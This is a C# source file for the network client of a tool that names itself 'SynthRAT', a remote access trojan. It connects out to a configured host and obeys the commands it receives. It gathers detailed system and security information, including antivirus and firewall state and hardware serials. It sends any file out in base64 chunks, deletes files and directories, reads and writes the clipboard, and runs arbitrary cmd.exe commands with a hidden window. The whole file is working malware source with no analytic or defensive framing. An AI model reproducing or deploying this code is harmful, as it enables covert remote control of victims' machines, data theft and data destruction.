// SynthRAT/windows/shared/Protocol.cs
using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Management;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Threading.Tasks;

namespace SynthRAT
{
    public sealed class ProtocolClient : IDisposable
    {
        private readonly string _host;
        private readonly int _port;
        private TcpClient? _tcp;
        private StreamReader? _reader;
        private StreamWriter? _writer;
        private readonly object _writeLock = new();
        private volatile bool _running = true;

        // ── Win32 clipboard P/Invoke ─────────────────────────────────────
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool OpenClipboard(IntPtr hWndNewOwner);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool CloseClipboard();
        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool EmptyClipboard();
        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr GetClipboardData(uint uFormat);
        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr SetClipboardData(uint uFormat, IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalAlloc(uint uFlags, UIntPtr dwBytes);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalLock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool GlobalUnlock(IntPtr hMem);
        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr GlobalFree(IntPtr hMem);

        private const uint CF_UNICODETEXT = 13;
        private const uint GMEM_MOVEABLE = 0x0002;

        public ProtocolClient(string host, int port) { _host = host; _port = port; }

        public async Task ConnectAsync(CancellationToken ct)
        {
            _tcp = new TcpClient { NoDelay = true };
            await _tcp.ConnectAsync(_host, _port, ct);
            var stream = _tcp.GetStream();
            _reader = new StreamReader(stream, new UTF8Encoding(false), false, 65536);
            _writer = new StreamWriter(stream, new UTF8Encoding(false), 65536) { AutoFlush = true, NewLine = "\n" };
        }

        public async Task RunAsync(CancellationToken ct)
        {
            while (_running && !ct.IsCancellationRequested)
            {
                string? line;
                try { line = await _reader!.ReadLineAsync(ct); }
                catch { break; }
                if (line == null) break;
                try { await DispatchAsync(line.Trim()); }
                catch (Exception ex) { await SendAsync("ERR|" + Escape(ex.Message)); }
            }
        }

        private async Task DispatchAsync(string line)
        {
            string cmd, args;
            if (line.StartsWith("{"))
            {
                try
                {
                    using var doc = System.Text.Json.JsonDocument.Parse(line);
                    cmd  = doc.RootElement.TryGetProperty("command", out var c) ? (c.GetString() ?? "").ToLowerInvariant() : "";
                    args = doc.RootElement.TryGetProperty("args", out var a) ? (a.GetString() ?? "") : "";
                }
                catch { (cmd, args) = SplitPipe(line); }
            }
            else { (cmd, args) = SplitPipe(line); }

            switch (cmd)
            {
                case "ping":          await SendAsync("PONG"); break;
                case "info":
                case "device_info":   await SendAsync("INFO|" + InfoJson()); break;
                case "storage_info":  await SendAsync("STORAGE_INFO|" + StorageInfoJson()); break;
                case "files_list":
                case "list_files":    await SendAsync("FILES|" + ListFiles(args)); break;
                case "file_get":
                case "download":      await SendFileAsync(args); break;
                case "file_delete":
                case "delete":        await SendAsync("FILE_DELETE|" + DeleteFile(args)); break;
                case "clipboard_get": await SendAsync("CLIPBOARD_GET|" + ClipboardGet()); break;
                case "clipboard_set": await SendAsync("CLIPBOARD_SET|" + ClipboardSet(args)); break;
                case "shell":
                case "exec":          await SendAsync("SHELL|" + Shell(args)); break;
                default:              await SendAsync("UNKNOWN_CMD|" + cmd); break;
            }
        }

        private static (string, string) SplitPipe(string line)
        {
            var idx = line.IndexOf('|');
            return idx < 0
                ? (line.Trim().ToLowerInvariant(), "")
                : (line.Substring(0, idx).Trim().ToLowerInvariant(), line.Substring(idx + 1));
        }

        public Task SendAsync(string line)
        {
            lock (_writeLock) { try { _writer!.WriteLine(line); } catch { } }
            return Task.CompletedTask;
        }

        private async Task SendFileAsync(string path)
        {
            try
            {
                if (!File.Exists(path)) { await SendAsync("FILE_GET|{\"success\":false,\"error\":\"not found\"}"); return; }
                var bytes = await File.ReadAllBytesAsync(path);
                var name = Path.GetFileName(path);
                await SendAsync($"FILE_CHUNK|START|{name}|{bytes.Length}");
                const int chunk = 32_768;
                for (int i = 0; i < bytes.Length; i += chunk)
                {
                    var slice = bytes.AsSpan(i, Math.Min(chunk, bytes.Length - i)).ToArray();
                    await SendAsync("FILE_CHUNK|DATA|" + Convert.ToBase64String(slice));
                    await Task.Delay(5);
                }
                await SendAsync("FILE_CHUNK|END");
            }
            catch (Exception e) { await SendAsync($"FILE_GET|{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"); }
        }

        private static string Escape(string s) =>
            s.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\r", "").Replace("\n", "\\n");

        // ═══════════════════════════════════════════════════════════════════
        //  ENRICHED InfoJson — everything the Windows INFO tab needs
        // ═══════════════════════════════════════════════════════════════════
        private static string InfoJson()
        {
            var sb = new StringBuilder();
            sb.Append('{');

            // ── Basic system ────────────────────────────────────────────
            var os = Environment.OSVersion;
            long totalRamBytes = 0;
            try { totalRamBytes = GC.GetGCMemoryInfo().TotalAvailableMemoryBytes; } catch { }
            long uptimeSec = 0;
            try { uptimeSec = Environment.TickCount64 / 1000; } catch { }
            long nowEpoch = DateTimeOffset.Now.ToUnixTimeSeconds();

            sb.Append("\"success\":true,");
            sb.Append($"\"platform\":\"windows\",");
            sb.Append($"\"hostname\":\"{Escape(Environment.MachineName)}\",");
            sb.Append($"\"user\":\"{Escape(Environment.UserName)}\",");
            sb.Append($"\"domain\":\"{Escape(Environment.UserDomainName ?? "")}\",");
            sb.Append($"\"os\":\"{Escape(os.VersionString)}\",");
            sb.Append($"\"os_version\":\"{Escape(os.Version.ToString())}\",");
            sb.Append($"\"os_platform\":\"{Escape(os.Platform.ToString())}\",");
            sb.Append($"\"os_full\":\"{Escape(RuntimeInformation.OSDescription)}\",");
            sb.Append($"\"arch\":\"{Escape(RuntimeInformation.OSArchitecture.ToString())}\",");
            sb.Append($"\"process_arch\":\"{Escape(RuntimeInformation.ProcessArchitecture.ToString())}\",");
            sb.Append($"\"processor_count\":{Environment.ProcessorCount},");
            sb.Append($"\"user_interactive\":{(Environment.UserInteractive ? "true" : "false")},");
            sb.Append($"\"total_ram_bytes\":{totalRamBytes},");
            sb.Append($"\"uptime_seconds\":{uptimeSec},");
            sb.Append($"\"boot_time_epoch\":{nowEpoch - uptimeSec},");
            sb.Append($"\"now_epoch\":{nowEpoch},");
            sb.Append($"\"timezone\":\"{Escape(TimeZoneInfo.Local.DisplayName)}\",");
            sb.Append($"\"timezone_id\":\"{Escape(TimeZoneInfo.Local.Id)}\",");
            sb.Append($"\"utc_offset_minutes\":{(int)TimeZoneInfo.Local.GetUtcOffset(DateTime.Now).TotalMinutes},");
            sb.Append($"\"culture\":\"{Escape(System.Globalization.CultureInfo.CurrentCulture.Name)}\",");
            sb.Append($"\"ui_culture\":\"{Escape(System.Globalization.CultureInfo.CurrentUICulture.Name)}\",");

            // ── Environment / paths ─────────────────────────────────────
            sb.Append("\"env\":{");
            sb.Append($"\"system_dir\":\"{Escape(Environment.SystemDirectory)}\",");
            sb.Append($"\"windows_dir\":\"{Escape(Environment.GetFolderPath(Environment.SpecialFolder.Windows))}\",");
            sb.Append($"\"program_files\":\"{Escape(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles))}\",");
            sb.Append($"\"user_profile\":\"{Escape(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile))}\",");
            sb.Append($"\"temp\":\"{Escape(Path.GetTempPath())}\",");
            sb.Append($"\"path_length\":{Environment.GetEnvironmentVariable("PATH")?.Length ?? 0},");
            sb.Append($"\"clr_version\":\"{Escape(Environment.Version.ToString())}\",");
            sb.Append($"\"command_line\":\"{Escape(Environment.CommandLine)}\"");
            sb.Append("},");

            // ── CPUs via WMI ────────────────────────────────────────────
            sb.Append("\"cpus\":[");
            try
            {
                using var searcher = new ManagementObjectSearcher(
                    "SELECT Name, Manufacturer, MaxClockSpeed, NumberOfCores, NumberOfLogicalProcessors, L2CacheSize, L3CacheSize, Architecture, SocketDesignation FROM Win32_Processor");
                bool first = true;
                foreach (var cpu in searcher.Get())
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(SafeStr(cpu["Name"]))}\",");
                    sb.Append($"\"manufacturer\":\"{Escape(SafeStr(cpu["Manufacturer"]))}\",");
                    sb.Append($"\"max_clock_mhz\":{SafeInt(cpu["MaxClockSpeed"])},");
                    sb.Append($"\"cores\":{SafeInt(cpu["NumberOfCores"])},");
                    sb.Append($"\"logical_processors\":{SafeInt(cpu["NumberOfLogicalProcessors"])},");
                    sb.Append($"\"l2_cache_kb\":{SafeInt(cpu["L2CacheSize"])},");
                    sb.Append($"\"l3_cache_kb\":{SafeInt(cpu["L3CacheSize"])},");
                    sb.Append($"\"architecture\":{SafeInt(cpu["Architecture"])},");
                    sb.Append($"\"socket\":\"{Escape(SafeStr(cpu["SocketDesignation"]))}\"");
                    sb.Append('}');
                }
            }
            catch { }
            sb.Append("],");

            // ── RAM modules via WMI ─────────────────────────────────────
            sb.Append("\"memory_modules\":[");
            try
            {
                using var searcher = new ManagementObjectSearcher(
                    "SELECT Capacity, Speed, Manufacturer, PartNumber, DeviceLocator, MemoryType, FormFactor FROM Win32_PhysicalMemory");
                bool first = true;
                foreach (var m in searcher.Get())
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"capacity_bytes\":{SafeLong(m["Capacity"])},");
                    sb.Append($"\"speed_mhz\":{SafeInt(m["Speed"])},");
                    sb.Append($"\"manufacturer\":\"{Escape(SafeStr(m["Manufacturer"]))}\",");
                    sb.Append($"\"part_number\":\"{Escape(SafeStr(m["PartNumber"]).Trim())}\",");
                    sb.Append($"\"slot\":\"{Escape(SafeStr(m["DeviceLocator"]))}\",");
                    sb.Append($"\"memory_type\":{SafeInt(m["MemoryType"])},");
                    sb.Append($"\"form_factor\":{SafeInt(m["FormFactor"])}");
                    sb.Append('}');
                }
            }
            catch { }
            sb.Append("],");

            // ── Disks via DriveInfo + Storage WMI ───────────────────────
            sb.Append("\"disks\":[");
            try
            {
                bool first = true;
                foreach (var d in DriveInfo.GetDrives())
                {
                    try
                    {
                        if (!d.IsReady) continue;
                        if (!first) sb.Append(',');
                        first = false;

                        string diskType = "Unknown";
                        try
                        {
                            using var searcher2 = new ManagementObjectSearcher(
                                "root\\Microsoft\\Windows\\Storage",
                                "SELECT FriendlyName, MediaType, BusType, Size FROM MSFT_PhysicalDisk");
                            foreach (var pd in searcher2.Get())
                            {
                                int mt = SafeInt(pd["MediaType"]);
                                int bt = SafeInt(pd["BusType"]);
                                diskType = mt switch
                                {
                                    3 => "HDD",
                                    4 => "SSD",
                                    5 => "SCM",
                                    _ => bt switch
                                    {
                                        17 => "NVMe",
                                        11 => "SATA",
                                        8 => "USB",
                                        _ => "Unknown"
                                    }
                                };
                                break;
                            }
                        }
                        catch { }

                        sb.Append('{');
                        sb.Append($"\"name\":\"{Escape(d.Name)}\",");
                        sb.Append($"\"label\":\"{Escape(d.VolumeLabel)}\",");
                        sb.Append($"\"format\":\"{Escape(d.DriveFormat)}\",");
                        sb.Append($"\"type\":\"{Escape(d.DriveType.ToString())}\",");
                        sb.Append($"\"media_type\":\"{Escape(diskType)}\",");
                        sb.Append($"\"total_bytes\":{d.TotalSize},");
                        sb.Append($"\"free_bytes\":{d.AvailableFreeSpace},");
                        sb.Append($"\"used_bytes\":{d.TotalSize - d.AvailableFreeSpace},");
                        sb.Append($"\"is_system\":{(d.Name.StartsWith(Path.GetPathRoot(Environment.SystemDirectory) ?? "C:\\") ? "true" : "false")}");
                        sb.Append('}');
                    }
                    catch { }
                }
            }
            catch { }
            sb.Append("],");

            // ── Network adapters ────────────────────────────────────────
            sb.Append("\"network_adapters\":[");
            try
            {
                bool first = true;
                foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
                {
                    if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                    if (!first) sb.Append(',');
                    first = false;

                    var props = ni.GetIPProperties();
                    string ipv4 = "";
                    string gateway = "";
                    string dns = "";
                    foreach (var ua in props.UnicastAddresses)
                    {
                        if (ua.Address.AddressFamily == AddressFamily.InterNetwork)
                        {
                            ipv4 = ua.Address.ToString();
                            break;
                        }
                    }
                    foreach (var gw in props.GatewayAddresses)
                    {
                        if (gw.Address.AddressFamily == AddressFamily.InterNetwork)
                        {
                            gateway = gw.Address.ToString();
                            break;
                        }
                    }
                    dns = string.Join(",", props.DnsAddresses
                        .Where(a => a.AddressFamily == AddressFamily.InterNetwork)
                        .Select(a => a.ToString()));

                    var mac = ni.GetPhysicalAddress();
                    string macStr = mac.GetAddressBytes().Length > 0
                        ? string.Join(":", mac.GetAddressBytes().Select(b => b.ToString("X2")))
                        : "";

                    long speed = 0;
                    try { speed = ni.Speed; } catch { }

                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(ni.Name)}\",");
                    sb.Append($"\"description\":\"{Escape(ni.Description)}\",");
                    sb.Append($"\"type\":\"{Escape(ni.NetworkInterfaceType.ToString())}\",");
                    sb.Append($"\"status\":\"{Escape(ni.OperationalStatus.ToString())}\",");
                    sb.Append($"\"ipv4\":\"{Escape(ipv4)}\",");
                    sb.Append($"\"gateway\":\"{Escape(gateway)}\",");
                    sb.Append($"\"dns\":\"{Escape(dns)}\",");
                    sb.Append($"\"mac\":\"{Escape(macStr)}\",");
                    sb.Append($"\"speed_bps\":{speed},");
                    sb.Append($"\"dhcp\":{(props.IsDhcpEnabled ? "true" : "false")}");
                    sb.Append('}');
                }
            }
            catch { }
            sb.Append("],");

            // ── BIOS ────────────────────────────────────────────────────
            sb.Append("\"bios\":{");
            try
            {
                using var s = new ManagementObjectSearcher(
                    "SELECT Manufacturer, SMBIOSBIOSVersion, ReleaseDate, SerialNumber, Name FROM Win32_BIOS");
                foreach (var b in s.Get())
                {
                    sb.Append($"\"manufacturer\":\"{Escape(SafeStr(b["Manufacturer"]))}\",");
                    sb.Append($"\"version\":\"{Escape(SafeStr(b["SMBIOSBIOSVersion"]))}\",");
                    sb.Append($"\"release_date\":\"{Escape(SafeStr(b["ReleaseDate"]))}\",");
                    sb.Append($"\"serial\":\"{Escape(SafeStr(b["SerialNumber"]))}\",");
                    sb.Append($"\"name\":\"{Escape(SafeStr(b["Name"]))}\"");
                    break;
                }
            }
            catch { }
            sb.Append("},");

            // ── Motherboard ─────────────────────────────────────────────
            sb.Append("\"motherboard\":{");
            try
            {
                using var s = new ManagementObjectSearcher(
                    "SELECT Manufacturer, Product, SerialNumber, Version FROM Win32_BaseBoard");
                foreach (var m in s.Get())
                {
                    sb.Append($"\"manufacturer\":\"{Escape(SafeStr(m["Manufacturer"]))}\",");
                    sb.Append($"\"product\":\"{Escape(SafeStr(m["Product"]))}\",");
                    sb.Append($"\"serial\":\"{Escape(SafeStr(m["SerialNumber"]))}\",");
                    sb.Append($"\"version\":\"{Escape(SafeStr(m["Version"]))}\"");
                    break;
                }
            }
            catch { }
            sb.Append("},");

            // ── GPU ─────────────────────────────────────────────────────
            sb.Append("\"gpus\":[");
            try
            {
                using var s = new ManagementObjectSearcher(
                    "SELECT Name, AdapterRAM, DriverVersion, VideoProcessor FROM Win32_VideoController");
                bool first = true;
                foreach (var g in s.Get())
                {
                    if (!first) sb.Append(',');
                    first = false;
                    sb.Append('{');
                    sb.Append($"\"name\":\"{Escape(SafeStr(g["Name"]))}\",");
                    sb.Append($"\"vram_bytes\":{SafeLong(g["AdapterRAM"])},");
                    sb.Append($"\"driver_version\":\"{Escape(SafeStr(g["DriverVersion"]))}\",");
                    sb.Append($"\"processor\":\"{Escape(SafeStr(g["VideoProcessor"]))}\"");
                    sb.Append('}');
                }
            }
            catch { }
            sb.Append("],");

            // ── Processes ───────────────────────────────────────────────
            int processCount = 0;
            string topProcesses = "";
            try
            {
                var procs = System.Diagnostics.Process.GetProcesses();
                processCount = procs.Length;
                var top = procs
                    .Where(p => { try { return p.WorkingSet64 > 0; } catch { return false; } })
                    .OrderByDescending(p => { try { return p.WorkingSet64; } catch { return 0; } })
                    .Take(5)
                    .Select(p =>
                    {
                        try { return $"{{\"name\":\"{Escape(p.ProcessName)}\",\"ram_bytes\":{p.WorkingSet64},\"pid\":{p.Id}}}"; }
                        catch { return "{}"; }
                    });
                topProcesses = string.Join(",", top);
            }
            catch { }
            sb.Append($"\"process_count\":{processCount},");
            sb.Append($"\"top_processes\":[{topProcesses}],");

            // ── Services ────────────────────────────────────────────────
            int serviceTotal = 0, serviceRunning = 0;
            try
            {
                using var s = new ManagementObjectSearcher("SELECT State FROM Win32_Service");
                foreach (var svc in s.Get())
                {
                    serviceTotal++;
                    if (SafeStr(svc["State"]) == "Running") serviceRunning++;
                }
            }
            catch { }
            sb.Append($"\"services\":{{\"total\":{serviceTotal},\"running\":{serviceRunning}}},");

            // ── Security ────────────────────────────────────────────────
            sb.Append("\"security\":{");
            try
            {
                bool defenderEnabled = false;
                try
                {
                    using var s = new ManagementObjectSearcher(
                        "root\\SecurityCenter2",
                        "SELECT RealTimeProtectionEnabled FROM AntiVirusProduct");
                    foreach (var av in s.Get())
                    {
                        if (SafeBool(av["RealTimeProtectionEnabled"])) defenderEnabled = true;
                        break;
                    }
                }
                catch { }

                bool firewallOn = false;
                try
                {
                    using var s = new ManagementObjectSearcher(
                        "root\\SecurityCenter2",
                        "SELECT FirewallEnabled FROM FirewallProduct");
                    foreach (var fw in s.Get())
                    {
                        firewallOn = SafeBool(fw["FirewallEnabled"]);
                        break;
                    }
                }
                catch { }

                sb.Append($"\"defender_realtime\":{(defenderEnabled ? "true" : "false")},");
                sb.Append($"\"firewall_enabled\":{(firewallOn ? "true" : "false")}");
            }
            catch { }
            sb.Append("},");

            // ── Updates ─────────────────────────────────────────────────
            sb.Append("\"updates\":{");
            try
            {
                using var s = new ManagementObjectSearcher(
                    "SELECT HotFixID, InstalledOn, Description FROM Win32_QuickFixEngineering");
                var dates = new List<DateTime>();
                int count = 0;
                foreach (var q in s.Get())
                {
                    count++;
                    var installedOn = SafeStr(q["InstalledOn"]);
                    if (DateTime.TryParse(installedOn, out var dt)) dates.Add(dt);
                }
                dates.Sort();
                var lastDate = dates.Count > 0 ? dates[dates.Count - 1].ToString("yyyy-MM-dd") : "";
                sb.Append($"\"count\":{count},");
                sb.Append($"\"last_installed\":\"{Escape(lastDate)}\"");
            }
            catch { }
            sb.Append("},");

            // ── Logged-in users ─────────────────────────────────────────
            int loggedInUsers = 0;
            try
            {
                using var s = new ManagementObjectSearcher(
                    "SELECT Name, LogonId FROM Win32_LogonSession WHERE LogonType = 2 OR LogonType = 10 OR LogonType = 11 OR LogonType = 12");
                foreach (var u in s.Get()) loggedInUsers++;
            }
            catch { }
            sb.Append($"\"logged_in_users\":{loggedInUsers},");

            // ── Printers / USB ──────────────────────────────────────────
            int printerCount = 0, usbCount = 0;
            try
            {
                using var s = new ManagementObjectSearcher("SELECT Name FROM Win32_Printer");
                foreach (var p in s.Get()) printerCount++;
            }
            catch { }
            try
            {
                using var s = new ManagementObjectSearcher("SELECT DeviceID FROM Win32_USBControllerDevice");
                var seen = new HashSet<string>();
                foreach (var u in s.Get())
                {
                    var dep = SafeStr(u["Dependent"]);
                    if (!string.IsNullOrEmpty(dep)) seen.Add(dep);
                }
                usbCount = seen.Count;
            }
            catch { }
            sb.Append($"\"printer_count\":{printerCount},");
            sb.Append($"\"usb_device_count\":{usbCount}");

            sb.Append('}');
            return sb.ToString();
        }

        // ── WMI safe getters ────────────────────────────────────────────
        private static string SafeStr(object? o) => o?.ToString() ?? "";
        private static int SafeInt(object? o) => int.TryParse(o?.ToString() ?? "0", out var v) ? v : 0;
        private static long SafeLong(object? o) => long.TryParse(o?.ToString() ?? "0", out var v) ? v : 0;
        private static bool SafeBool(object? o)
        {
            if (o == null) return false;
            if (o is bool b) return b;
            var s = o.ToString()?.ToLowerInvariant();
            return s == "true" || s == "1";
        }

        private static string StorageInfoJson()
        {
            var root = Path.GetPathRoot(Environment.SystemDirectory) ?? "C:\\";
            var info = new DriveInfo(root);
            return $"{{\"success\":true,\"drive\":\"{Escape(root)}\",\"total\":{info.TotalSize},\"free\":{info.AvailableFreeSpace}}}";
        }

        private static string ListFiles(string path)
        {
            try
            {
                if (string.IsNullOrWhiteSpace(path)) path = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
                if (!Directory.Exists(path)) return "{\"success\":false,\"error\":\"not a directory\"}";
                var sb = new StringBuilder("{\"success\":true,\"path\":\"" + Escape(path) + "\",\"entries\":[");
                bool first = true;
                foreach (var e in Directory.EnumerateFileSystemEntries(path))
                {
                    if (!first) sb.Append(',');
                    first = false;
                    bool isDir = Directory.Exists(e);
                    long size = isDir ? 0 : new FileInfo(e).Length;
                    sb.Append($"{{\"name\":\"{Escape(Path.GetFileName(e))}\",\"dir\":{(isDir ? "true" : "false")},\"size\":{size}}}");
                }
                sb.Append("]}");
                return sb.ToString();
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string DeleteFile(string path)
        {
            try
            {
                if (File.Exists(path)) { File.Delete(path); return "{\"success\":true}"; }
                if (Directory.Exists(path)) { Directory.Delete(path, true); return "{\"success\":true}"; }
                return "{\"success\":false,\"error\":\"not found\"}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string ClipboardGet()
        {
            try
            {
                if (!OpenClipboard(IntPtr.Zero))
                    return "{\"success\":false,\"error\":\"open failed\"}";
                try
                {
                    var h = GetClipboardData(CF_UNICODETEXT);
                    if (h == IntPtr.Zero)
                        return "{\"success\":true,\"text\":\"\"}";
                    var p = GlobalLock(h);
                    if (p == IntPtr.Zero)
                        return "{\"success\":false,\"error\":\"lock failed\"}";
                    try
                    {
                        var text = Marshal.PtrToStringUni(p) ?? "";
                        return $"{{\"success\":true,\"text\":\"{Escape(text)}\"}}";
                    }
                    finally { GlobalUnlock(h); }
                }
                finally { CloseClipboard(); }
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string ClipboardSet(string args)
        {
            try
            {
                var idx = args.IndexOf('|');
                var text = idx < 0 ? args : args.Substring(0, idx);
                var bytes = Encoding.Unicode.GetBytes(text + "\0");
                var hGlobal = GlobalAlloc(GMEM_MOVEABLE, (UIntPtr)bytes.Length);
                if (hGlobal == IntPtr.Zero)
                    return "{\"success\":false,\"error\":\"alloc failed\"}";
                var p = GlobalLock(hGlobal);
                if (p == IntPtr.Zero)
                {
                    GlobalFree(hGlobal);
                    return "{\"success\":false,\"error\":\"lock failed\"}";
                }
                try { Marshal.Copy(bytes, 0, p, bytes.Length); }
                finally { GlobalUnlock(hGlobal); }

                if (!OpenClipboard(IntPtr.Zero))
                {
                    GlobalFree(hGlobal);
                    return "{\"success\":false,\"error\":\"open failed\"}";
                }
                try
                {
                    EmptyClipboard();
                    if (SetClipboardData(CF_UNICODETEXT, hGlobal) == IntPtr.Zero)
                    {
                        GlobalFree(hGlobal);
                        return "{\"success\":false,\"error\":\"set failed\"}";
                    }
                }
                finally { CloseClipboard(); }
                return "{\"success\":true}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        private static string Shell(string command)
        {
            try
            {
                var psi = new System.Diagnostics.ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = "/c " + command,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                };
                using var p = System.Diagnostics.Process.Start(psi)!;
                var output = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
                p.WaitForExit(30_000);
                return $"{{\"success\":true,\"output\":\"{Escape(output)}\"}}";
            }
            catch (Exception e) { return $"{{\"success\":false,\"error\":\"{Escape(e.Message)}\"}}"; }
        }

        public void Dispose()
        {
            _running = false;
            try { _writer?.Dispose(); } catch { }
            try { _reader?.Dispose(); } catch { }
            try { _tcp?.Close(); } catch { }
        }
    }
}
